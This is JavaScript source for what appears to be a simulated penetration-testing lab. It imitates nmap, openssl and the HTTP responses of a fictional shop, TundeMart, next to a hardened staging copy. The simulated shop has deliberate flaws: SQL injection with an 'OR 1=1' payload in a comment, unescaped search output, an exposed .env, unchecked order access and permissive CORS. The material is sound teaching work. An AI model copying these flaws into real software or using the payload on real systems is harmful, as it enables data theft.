    if (!files.length) return result(`${name}(stdin)= ${digest(stdin || '')}\n`);
    let out = '';
    const errs = [];
    for (const f of files) {
      const r = readFile(m, f, user, 'openssl dgst');
      if (r.err) errs.push(r.err);
      else out += `${name}(${f})= ${digest(r.text)}\n`;
    }
    return result(out, errs.length ? errs.join('\n') + '\n' : '', errs.length ? 1 : 0);
  }
  if (sub !== 's_client') return unsupported(`openssl ${sub} is not available here. This lab knows openssl version, openssl dgst, openssl rand and openssl s_client.`);
  let target = null;
  let want = null;
  let brief = false;
  let lowSecurity = false;
  for (let i = 0; i < rest.length; i++) {
    const a = rest[i];
    if (a === '-connect') target = rest[++i] || '';
    else if (a === '-servername') i++;
    else if (a === '-brief') brief = true;
    else if (a === '-cipher') lowSecurity = /@SECLEVEL=0/i.test(rest[++i] || '');
    else if (a === '-showcerts' || a === '-quiet') continue;
    else if (['-tls1', '-tls1_1', '-tls1_2', '-tls1_3'].includes(a)) want = { '-tls1': 'TLSv1', '-tls1_1': 'TLSv1.1', '-tls1_2': 'TLSv1.2', '-tls1_3': 'TLSv1.3' }[a];
    else return unsupported(`openssl s_client ${a} is not available here. Try: openssl s_client -connect HOST:443 -brief, and add -tls1_2 (or -tls1_3, -tls1_1, -tls1) to ask for one TLS version.`);
  }
  if (!target) return unsupported('openssl s_client needs a server to talk to: openssl s_client -connect shop.tundemart.internal:443 -brief');
  const mm = /^([^:]+):(\d+)$/.exec(target);
  if (!mm) return fail(`s_client: -connect wants HOST:PORT, for example shop.tundemart.internal:443`);
  const host = mm[1];
  const port = Number(mm[2]);
  const t = lookupTarget(sh, host, 'openssl');
  if (t.block) return t.block;
  if ((want === 'TLSv1' || want === 'TLSv1.1') && !lowSecurity) {
    return result('', `40F7E1B2D57F0000:error:0A0000BF:SSL routines:tls_setup_handshake:no protocols available:../ssl/statem/statem_lib.c:104:\n${NOTE}OpenSSL 3 on this workstation refuses ${want === 'TLSv1' ? 'TLS 1.0' : 'TLS 1.1'} itself, because it is no longer safe. To test whether a server still accepts it, lower your own client's security level for this one test by adding: -cipher "DEFAULT:@SECLEVEL=0"\n`, 1);
  }
  let ip = t.ip;
  if (t.self && sh.host === 'web01') ip = '10.10.0.21';
  const site = t.public ? (port === 443 ? TLS_SITES.public : null) : TLS_SITES[ip] && port === 443 ? TLS_SITES[ip] : null;
  const open = t.public ? port === 443 || port === 80 : (PORTS[ip] || []).some((p) => p[0] === port);
  if (!open) return result('', `40C7D8A1E37F0000:error:8000006F:system library:BIO_connect:Connection refused:../crypto/bio/bio_sock2.c:114:calling connect()\nconnect:errno=111\n`, 1);
  if (!site) return result('', `CONNECTED(00000003)\n40C7D8A1E37F0000:error:0A00010B:SSL routines:ssl3_get_record:wrong version number:../ssl/record/ssl3_record.c:354:\n---\nno peer certificate available\n---\n${NOTE}port ${port} answered, but not with TLS: it is a plain, unencrypted service.\n`, 1);
  const version = want || site.versions[site.versions.length - 1];
  if (!site.versions.includes(version)) {
    return result('', `CONNECTED(00000003)\n40C7D8A1E37F0000:error:0A00042E:SSL routines:ssl3_read_bytes:tlsv1 alert protocol version:../ssl/record/rec_layer_s3.c:1584:SSL alert number 70\n---\nno peer certificate available\n---\nNo client certificate CA names sent\n---\nSSL handshake has read 7 bytes and written ${version === 'TLSv1.3' ? 232 : 108} bytes\n---\nNew, (NONE), Cipher is (NONE)\n---\n${NOTE}${host} refused ${version.replace('TLSv1', 'TLS 1').replace(/^TLS 1$/, 'TLS 1.0')}: it does not offer that version.\n`, 1);
  }
  const cipher = TLS_CIPHER[version];
  const old = version === 'TLSv1' || version === 'TLSv1.1';
  const leaf = site.chain[0];
  if (brief) {
    return result(`CONNECTION ESTABLISHED\nProtocol version: ${version}\nCiphersuite: ${cipher}\nPeer certificate: ${leaf.s}\nHash used: ${old ? 'MD5-SHA1' : 'SHA256'}\nSignature type: ${old ? 'RSA' : site.sigType}\nVerification: OK\nServer Temp Key: X25519, 253 bits\nDONE\n`);
  }
  const depthLines = site.chain.map((c, i) => `depth=${i} ${c.s}\nverify return:1`).reverse().join('\n');
  const chain = site.chain.map((c, i) => ` ${i} s:${c.s}\n   i:${c.i}\n   a:PKEY: ${c.key} (bit); sigalg: ${c.sig}\n   v:NotBefore: ${c.from}; NotAfter: ${c.to}`).join('\n');
  return result(`CONNECTED(00000003)\n${depthLines}\n---\nCertificate chain\n${chain}\n---\nServer certificate\nsubject=${leaf.s}\nissuer=${leaf.i}\n---\nNo client certificate CA names sent\nPeer signing digest: ${old ? 'MD5-SHA1' : 'SHA256'}\nPeer signature type: ${old ? 'RSA' : site.sigType}\nServer Temp Key: X25519, 253 bits\n---\nSSL handshake has read 3215 bytes and written 412 bytes\nVerification: OK\n---\nNew, ${version}, Cipher is ${cipher}\nServer public key is ${site.bits} bit\nSecure Renegotiation IS ${version === 'TLSv1.3' ? 'NOT ' : ''}supported\n---\nSSL-Session:\n    Protocol  : ${version}\n    Cipher    : ${cipher}\n    Verify return code: 0 (ok)\n---\nDONE\n`);
}

function parseUrl(url) {
  const mm = /^(?:(https?):\/\/)?([^/:?#]+)(?::(\d+))?([^?#]*)(?:\?([^#]*))?/.exec(url);
  if (!mm) return null;
  const scheme = mm[1] || 'http';
  return { scheme, host: mm[2], port: Number(mm[3] || (scheme === 'https' ? 443 : 80)), path: mm[4] || '/', query: mm[5] || '' };
}

function decodeQuery(q) {
  const out = {};
  for (const part of q.split('&').filter(Boolean)) {
    // Split at the first "=" only: a value such as "1=1" keeps its own "=".
    const eq = part.indexOf('=');
    const k = eq < 0 ? part : part.slice(0, eq);
    const v = eq < 0 ? '' : part.slice(eq + 1);
    try {
      out[decodeURIComponent(k)] = decodeURIComponent(v.replace(/\+/g, ' '));
    } catch {
      out[k] = v;
    }
  }
  return out;
}

const htmlEscape = (s) => String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;').replace(/'/g, '&#x27;');

// The public website, as any customer sees it. It leaks what real small-business sites often do:
// staff names and roles, the email address format and the technology stack (OSINT, Module 7).
const PUBLIC_PAGES = {
  '/': `<!doctype html>
<html><head><title>TundeMart | Fresh groceries delivered across Lagos</title></head>
<body>
<h1>TundeMart</h1>
<p>Rice, beans, garri and more, delivered across Lagos since 2019.</p>
<p><a href="/about">About us</a> | <a href="/careers">Careers</a> | <a href="/contact">Contact</a></p>
<p>Staff: <a href="https://mail.tundemart.example/">webmail</a> | <a href="https://vpn.tundemart.example/">work from home</a></p>
</body></html>
`,
  '/about': `<!doctype html>
<html><head><title>About TundeMart</title></head>
<body>
<h1>About us</h1>
<p>Tunde Bakare started TundeMart as a market stall in Yaba in 2019. Today we deliver groceries to homes all over Lagos.</p>
<h2>Meet the team</h2>
<ul>
<li>Tunde Bakare, founder and managing director</li>
<li>Zainab Yusuf, operations manager</li>
<li>Chidi Okafor, IT and website. Chidi built our online shop himself!</li>
</ul>
</body></html>
`,
  '/careers': `<!doctype html>
<html><head><title>Careers at TundeMart</title></head>
<body>
<h1>Join our team</h1>
<h2>Junior web developer (posted 2 March 2026)</h2>
<p>Help Chidi run our online shop. You will work with Python 3.10 and Flask, MySQL 8 and nginx 1.18 on Ubuntu 22.04 servers.</p>
<p>A plus: experience moving our old staging server to a new home, and looking after our staff VPN.</p>
<p>Apply to careers@tundemart.example with your CV.</p>
</body></html>
`,
  '/contact': `<!doctype html>
<html><head><title>Contact TundeMart</title></head>
<body>
<h1>Contact us</h1>
<p>Orders and deliveries: hello@tundemart.example</p>
<p>Problems with the website: chidi@tundemart.example</p>
<p>Office: Yaba, Lagos. Open Monday to Saturday, 8:00 to 18:00.</p>
</body></html>
`,
};

function httpResponse(sh, t, u, method, reqHeaders = [], body = '') {
  const date = ['Date', 'Thu, 12 Mar 2026 08:15:42 GMT'];
  const mk = (status, reason, headers, body) => {
    const b = method === 'HEAD' ? '' : body;
    return { status, reason, headers: [...headers.slice(0, 1), date, ...headers.slice(1), ['Content-Length', String(utf8(body).length)]], body: b };
  };
  let ip = t.ip;
  if (t.self && sh.host === 'web01') ip = '10.10.0.21';
  if (t.self && sh.host === 'lab') return { refused: true };
  const q = decodeQuery(u.query);
  if (t.public) {
    if (u.scheme === 'http') return mk(301, 'Moved Permanently', [['Server', 'nginx'], ['Content-Type', 'text/html'], ['Location', `https://${u.host}${u.path}`]], '<html><body>301 Moved Permanently</body></html>\n');
    const headers = [['Server', 'nginx'], ['Content-Type', 'text/html; charset=utf-8'], ['Strict-Transport-Security', 'max-age=31536000; includeSubDomains'], ['X-Content-Type-Options', 'nosniff']];
    const page = PUBLIC_PAGES[u.path.replace(/\/+$/, '') || '/'];
    if (!page) return mk(404, 'Not Found', headers, '<html><head><title>404 Not Found</title></head><body><h1>404 Not Found</h1></body></html>\n');
    return mk(200, 'OK', headers, page);
  }
  if (ip === '10.10.0.21' && u.port === 8080) {
    const simple = [['Server', 'SimpleHTTP/0.6 Python/3.10.12'], ['Content-Type', 'text/html; charset=utf-8']];
    const file = u.path.replace(/^\/+/, '');
    if (file === '' || file === 'index.html') {
      return mk(200, 'OK', simple, '<!DOCTYPE HTML>\n<html><head><title>Directory listing for /</title></head><body>\n<h1>Directory listing for /</h1>\n<ul>\n<li><a href="todo.txt">todo.txt</a></li>\n<li><a href="db-dump-old.sql">db-dump-old.sql</a></li>\n</ul>\n</body></html>\n');
    }
    if (file === 'todo.txt') return mk(200, 'OK', [simple[0], ['Content-Type', 'text/plain']], TODO_TXT);
    if (file === 'db-dump-old.sql') {
      if (method === 'HEAD') return { status: 200, reason: 'OK', headers: [simple[0], date, ['Content-Type', 'application/sql'], ['Content-Length', '2483119']], body: '' };
      return { stop: 'db-dump-old.sql is a copy of the shop database: customers\' names, phone numbers and delivery addresses. Your rules of engagement say to stop at personal data, so do not download it. Record that it is exposed to anyone on port 8080 and tell Zainab now, not at the end of the week.' };
    }
    return mk(404, 'File not found', simple, '<!DOCTYPE HTML>\n<html><head><title>Error response</title></head><body>\n<h1>Error response</h1>\n<p>Error code: 404</p>\n<p>Message: File not found.</p>\n</body></html>\n');
  }
  const ports = (PORTS[ip] || []).map((p) => p[0]);
  if (!ports.includes(u.port)) return { refused: true };
  const hardened = ip === '10.10.0.22';
  if (ip !== '10.10.0.21' && !hardened) return { refused: true };
  if (hardened && u.scheme === 'http') {
    const to = `https://${u.host}${u.path}${u.query ? '?' + u.query : ''}`;
    return mk(301, 'Moved Permanently', [['Server', 'nginx'], ['Content-Type', 'text/html'], ['Location', to]], '<html><body>301 Moved Permanently</body></html>\n');
  }
  const base = hardened
    ? [['Server', 'nginx'], ['Content-Type', 'text/html; charset=utf-8'], ['Set-Cookie', 'session=7c1f9e04a2b86d35f0e1c7a9b4d25e68; Path=/; HttpOnly; Secure; SameSite=Lax'], ['Strict-Transport-Security', 'max-age=31536000; includeSubDomains'], ['Content-Security-Policy', "default-src 'self'; script-src 'self'; frame-ancestors 'none'"], ['X-Frame-Options', 'DENY'], ['X-Content-Type-Options', 'nosniff'], ['Referrer-Policy', 'strict-origin-when-cross-origin']]
    : [['Server', 'nginx/1.18.0 (Ubuntu)'], ['Content-Type', 'text/html; charset=utf-8'], ['Set-Cookie', 'session=4f2a9c1e7b; Path=/']];
  const cookieSent = (reqHeaders.find((h) => h[0].toLowerCase() === 'cookie') || [])[1] || '';
  if (/(^|;\s*)session=/.test(cookieSent)) base.splice(2, 1);
  const json = (status, reason, body, extra = []) => mk(status, reason, [base[0], ['Content-Type', 'application/json'], ...extra, ...base.slice(2).filter((h) => h[0] !== 'Set-Cookie')], body);
  const path = u.path.replace(/\/+$/, '') || '/';
  const readOnly = method === 'GET' || method === 'HEAD';
  const origin = (reqHeaders.find((h) => h[0].toLowerCase() === 'origin') || [])[1];
  const notAllowed = () => mk(405, 'Not Allowed', [base[0], ['Content-Type', 'text/html']], '<html><body><h1>405 Not Allowed</h1></body></html>\n');
  if (path === '/api/products') {
    const cors = [];
    if (origin && !hardened) cors.push(['Access-Control-Allow-Origin', origin], ['Access-Control-Allow-Credentials', 'true']);
    if (origin && hardened && origin === 'https://www.tundemart.example') cors.push(['Access-Control-Allow-Origin', origin], ['Vary', 'Origin']);
    if (method === 'OPTIONS') {
      const preflight = cors.length ? [...cors, ['Access-Control-Allow-Methods', 'GET, HEAD, OPTIONS']] : [];
      return { status: 204, reason: 'No Content', headers: [base[0], date, ['Allow', 'GET, HEAD, OPTIONS'], ...preflight], body: '' };
    }
    if (!readOnly) return json(405, 'Method Not Allowed', '{"error": "method not allowed"}\n', [['Allow', 'GET, HEAD, OPTIONS'], ...cors]);
    const id = q.id ?? '';
    const items = { 1: ['Ofada rice (5 kg)', 9500], 2: ['Honey beans (2 kg)', 4200], 3: ['Yellow garri (5 kg)', 6800], 4: ['Basmati rice (5 kg)', 12500], 5: ["Mama's Kitchen palm oil (1 L)", 3100], 6: ['Groundnut oil (1 L)', 3600], 7: ['Long grain rice (50 kg)', 78000] };
    if (/^\d+$/.test(id)) {
      const item = items[id];
      if (!item) return json(404, 'Not Found', '{"error": "no product with that id"}\n', cors);
      return json(200, 'OK', `{"id": ${id}, "name": "${item[0]}", "price_naira": ${item[1]}}\n`, cors);
    }
    if (hardened) return json(400, 'Bad Request', '{"error": "id must be a whole number"}\n', cors);
    // The live shop glues the id into its SQL and returns the first matching row, so an
    // always-true condition such as "3 OR 1=1" brings back the first product in the table.
    const orCheck = id.match(/^\s*(\d+)\s+or\s+(\d+)\s*=\s*(\d+)\s*$/i);
    if (orCheck) {
      const pick = Number(orCheck[2]) === Number(orCheck[3]) ? '1' : String(Number(orCheck[1]));
      const found = items[pick];
      if (!found) return json(404, 'Not Found', '{"error": "no product with that id"}\n', cors);
      return json(200, 'OK', `{"id": ${pick}, "name": "${found[0]}", "price_naira": ${found[1]}}\n`, cors);
    }
    return json(500, 'Internal Server Error', `{"error": "You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near '${id.replace(/"/g, '\\"')}' at line 1"}\n`, cors);
  }
  if (path === '/login') {
    if (method === 'POST') {
      // Staging refuses a login post unless it carries the form's token and the session cookie the token belongs to.
      if (hardened) {
        const form = decodeQuery(body);
        const ownSession = /(^|;\s*)session=7c1f9e04a2b86d35f0e1c7a9b4d25e68(;|$)/.test(cookieSent);
        if (form.csrf_token !== STAGING_CSRF || !ownSession) return mk(403, 'Forbidden', base, CSRF_FAILED);
      }
      return mk(200, 'OK', base, LOGIN_FAILED);
    }
    return readOnly ? mk(200, 'OK', base, hardened ? STAGING_LOGIN : SHOP_LOGIN) : notAllowed();
  }
  if (!readOnly) return notAllowed();
  const orderPath = path.match(/^\/api\/orders\/(\d+)$/);
  if (orderPath) {
    // The live shop checks only that someone is signed in; staging also checks that the order is theirs.
    const n = Number(orderPath[1]);
    const sessions = hardened ? STAGING_TEST_SESSIONS : SHOP_TEST_SESSIONS;
    const sid = (cookieSent.match(/(?:^|;\s*)session=([0-9a-f]+)/) || [])[1];
    const user = sessions[sid];
    if (!user) return json(401, 'Unauthorized', '{"error": "sign in first"}\n');
    const order = TEST_ORDERS[n];
    if (hardened) {
      if (!order || order.customer_id !== user) return json(404, 'Not Found', '{"error": "no such order"}\n');
      return json(200, 'OK', orderJson(n, order));
    }
    if (order) return json(200, 'OK', orderJson(n, order));
    if (n >= 10001 && n <= 10560) return { stop: `The shop would have answered 200 with order ${n}: a real customer's name, phone number and delivery address. Rule 5 says stop at personal data, so do not request real customers' orders. Prove the flaw with your two test accounts instead (see ~/test-accounts.txt), and tell Zainab.` };
    return json(404, 'Not Found', '{"error": "no such order"}\n');
  }
  if (path === '/') return mk(200, 'OK', base, SHOP_HOME);
  if (path === '/account') return mk(302, 'Found', [base[0], ['Content-Type', 'text/html'], ['Location', '/login']], '');
  if (path === '/robots.txt') return mk(200, 'OK', [base[0], ['Content-Type', 'text/plain']], ROBOTS);
  if (path === '/admin') return mk(403, 'Forbidden', [base[0], ['Content-Type', 'text/html']], '<html><body><h1>403 Forbidden</h1></body></html>\n');
  if (path === '/.env') {
    if (hardened) return mk(404, 'Not Found', [base[0], ['Content-Type', 'text/html']], '<html><body><h1>404 Not Found</h1></body></html>\n');
    return mk(200, 'OK', [base[0], ['Content-Type', 'application/octet-stream']], ENV_FILE);
  }
  if (path === '/search') {
    const term = q.q ?? '';
    const shown = hardened ? htmlEscape(term) : term;
    return mk(200, 'OK', base, `<!doctype html>\n<html><body>\n<p>Results for: <b>${shown}</b></p>\n<p>0 products found.</p>\n</body></html>\n`);
  }
  return mk(404, 'Not Found', [base[0], ['Content-Type', 'text/html']], '<html><body><h1>404 Not Found</h1></body></html>\n');
}

function nmapCmd({ sh, args }) {
  let version = false;
  let portSpec = null;
  const targets = [];
  for (let i = 0; i < args.length; i++) {
    const a = args[i];
    if (a === '-sV' || a === '-A') version = true;
    else if (a === '-p') portSpec = args[++i];
    else if (/^-p\S+/.test(a)) portSpec = a.slice(2);
    else if (['-sT', '-sS', '-Pn', '-T4', '-T3', '-F', '-n', '-v', '--open'].includes(a)) continue;
    else if (a.startsWith('-')) return unsupported(`nmap ${a} is not available here. Try nmap HOST, nmap -sV HOST or nmap -p 22,80 HOST.`);
    else targets.push(a);
  }
  if (!targets.length) return fail('nmap: no target given. Example: nmap -sV shop.tundemart.internal');
  let wanted = null;
  if (portSpec && portSpec !== '-') {
    wanted = new Set();
    for (const part of portSpec.split(',')) {
      const [a, b] = part.split('-').map(Number);
      if (b) for (let k = a; k <= b; k++) wanted.add(k);
      else wanted.add(a);
    }
  }
  let out = 'Starting Nmap 7.94 ( https://nmap.org ) at 2026-03-12 09:16 WAT\n';
  let errs = '';
  let up = 0;
  let scanned = 0;
  for (const target of targets) {
    const t = lookupTarget(sh, target, 'nmap');
    if (t.block) {
      errs += t.block.stderr;
      continue;
    }
    scanned++;
    const ip = t.self ? HOSTS[sh.host].ip : t.ip;
    let ports = (PORTS[ip] || []).filter((p) => !wanted || wanted.has(p[0]));
    if (ip === '10.10.0.5') ports = [[22, 'ssh', 'OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0)']].filter((p) => !wanted || wanted.has(p[0]));
    up++;
    const label = target === ip ? (NAME_OF[ip] ? `${NAME_OF[ip]} (${ip})` : ip) : `${target} (${ip})`;
    out += `Nmap scan report for ${label}\nHost is up (0.00041s latency).\n`;
    const total = wanted ? wanted.size : 1000;
    if (total - ports.length > 0) out += `Not shown: ${total - ports.length} closed tcp ports (conn-refused)\n`;
    if (ports.length) {
      out += version ? 'PORT     STATE SERVICE       VERSION\n' : 'PORT     STATE SERVICE\n';
      for (const [port, svc, ver] of ports) {
        const p = `${port}/tcp`.padEnd(8);
        out += version ? `${p} open  ${svc.padEnd(13)} ${ver}\n` : `${p} open  ${svc}\n`;
      }
    }
    out += '\n';
  }
  if (!scanned) return result('', errs, 1);
  out += `Nmap done: ${scanned} IP address${scanned === 1 ? '' : 'es'} (${up} host${up === 1 ? '' : 's'} up) scanned in ${version ? '8.12' : '0.41'} seconds\n`;
  return result(out, errs, 0);
}

// ---------------------------------------------------------------------------------------------
// Encodings and hashing (synchronous, so the shell never waits)
// ---------------------------------------------------------------------------------------------
function utf8(text) {
  return new TextEncoder().encode(String(text));
}

function toBase64(text) {
  const bytes = utf8(text);
  const abc = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';
  let out = '';
  for (let i = 0; i < bytes.length; i += 3) {
    const n = (bytes[i] << 16) | ((bytes[i + 1] || 0) << 8) | (bytes[i + 2] || 0);
    out += abc[(n >> 18) & 63] + abc[(n >> 12) & 63] + (i + 1 < bytes.length ? abc[(n >> 6) & 63] : '=') + (i + 2 < bytes.length ? abc[n & 63] : '=');
  }
  return out;
}

function fromBase64(s) {
  const abc = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';
  if (!/^[A-Za-z0-9+/]*={0,2}$/.test(s) || s.length % 4 === 1) throw new Error('bad');
  const bytes = [];
  for (let i = 0; i < s.length; i += 4) {
    const c = [0, 1, 2, 3].map((k) => (s[i + k] === '=' || s[i + k] === undefined ? -1 : abc.indexOf(s[i + k])));
    const n = (c[0] << 18) | (c[1] << 12) | ((c[2] < 0 ? 0 : c[2]) << 6) | (c[3] < 0 ? 0 : c[3]);
    bytes.push((n >> 16) & 255);
    if (c[2] >= 0) bytes.push((n >> 8) & 255);
    if (c[3] >= 0) bytes.push(n & 255);
  }
  return new TextDecoder().decode(new Uint8Array(bytes));
}

export function sha256Hex(text) {
  return toHex(sha256Bytes(utf8(text)));
}

const toHex = (bytes) => Array.from(bytes, (b) => b.toString(16).padStart(2, '0')).join('');

/** HMAC-SHA256 of text with a text key, as `openssl dgst -sha256 -hmac KEY` prints it. */
export function hmacSha256Hex(key, text) {
  let k = utf8(key);
  if (k.length > 64) k = sha256Bytes(k);
  const block = new Uint8Array(64);
  block.set(k);
  const pad = (byte) => block.map((b) => b ^ byte);
  const msg = utf8(text);
  const inner = new Uint8Array(64 + msg.length);
  inner.set(pad(0x36));
  inner.set(msg, 64);
  const outer = new Uint8Array(64 + 32);
  outer.set(pad(0x5c));
  outer.set(sha256Bytes(inner), 64);
  return toHex(sha256Bytes(outer));
}

function sha256Bytes(bytes) {
  const K = [
    0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5, 0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174,
    0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da, 0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967,
    0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85, 0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
    0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3, 0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2,
  ];
  const len = bytes.length;
  const withPad = new Uint8Array(((len + 9 + 63) >> 6) << 6);
  withPad.set(bytes);
  withPad[len] = 0x80;
  const bits = len * 8;
  const dv = new DataView(withPad.buffer);
  dv.setUint32(withPad.length - 4, bits >>> 0);
  dv.setUint32(withPad.length - 8, Math.floor(bits / 2 ** 32));
  const H = [0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a, 0x510e527f, 0x9b05688c, 0x1f83d9ab, 0x5be0cd19];
  const w = new Uint32Array(64);
  const rotr = (x, n) => (x >>> n) | (x << (32 - n));
  for (let off = 0; off < withPad.length; off += 64) {
    for (let i = 0; i < 16; i++) w[i] = dv.getUint32(off + i * 4);
    for (let i = 16; i < 64; i++) {
      const s0 = rotr(w[i - 15], 7) ^ rotr(w[i - 15], 18) ^ (w[i - 15] >>> 3);
      const s1 = rotr(w[i - 2], 17) ^ rotr(w[i - 2], 19) ^ (w[i - 2] >>> 10);
      w[i] = (w[i - 16] + s0 + w[i - 7] + s1) >>> 0;
    }
    let [a, b, c, d, e, f, g, h] = H;
    for (let i = 0; i < 64; i++) {
      const S1 = rotr(e, 6) ^ rotr(e, 11) ^ rotr(e, 25);
      const ch = (e & f) ^ (~e & g);
      const t1 = (h + S1 + ch + K[i] + w[i]) >>> 0;
      const S0 = rotr(a, 2) ^ rotr(a, 13) ^ rotr(a, 22);
      const maj = (a & b) ^ (a & c) ^ (b & c);
      const t2 = (S0 + maj) >>> 0;
      h = g;
      g = f;
      f = e;
      e = (d + t1) >>> 0;
      d = c;
      c = b;
      b = a;
      a = (t1 + t2) >>> 0;
    }
    H[0] = (H[0] + a) >>> 0;
    H[1] = (H[1] + b) >>> 0;
    H[2] = (H[2] + c) >>> 0;
    H[3] = (H[3] + d) >>> 0;
    H[4] = (H[4] + e) >>> 0;
    H[5] = (H[5] + f) >>> 0;
    H[6] = (H[6] + g) >>> 0;
    H[7] = (H[7] + h) >>> 0;
  }
  const out = new Uint8Array(32);
  const ov = new DataView(out.buffer);
  H.forEach((x, i) => ov.setUint32(i * 4, x));
  return out;
}

/** The lab's data files, so lessons can hand the same evidence to Python with %% file blocks. */
export const LAB_FILES = { 'web-0307.csv': WEB_0307_CSV, 'access-0307.log': ACCESS_0307_LOG, 'scope.txt': SCOPE_TXT, 'roe.txt': ROE_TXT, 'ct-search.txt': CT_SEARCH, 'auth.log': AUTH_LOG, 'access.log': ACCESS_LOG, 'admin-2026-03-04.log': ADMIN_LOG, 'orders-api.log': ORDERS_LOG, 'test-accounts.txt': TEST_ACCOUNTS, 'alerts.json': ALERTS_JSON, 'flows.csv': FLOWS_CSV, 'inventory.csv': INVENTORY_CSV, 'dns.log': DNS_LOG, 'dhcp-leases.csv': DHCP_LEASES, 'intel-bulletin.txt': INTEL_TXT, 'pos-update.bin': POS_UPDATE, 'pos-update-mirror.bin': POS_MIRROR };
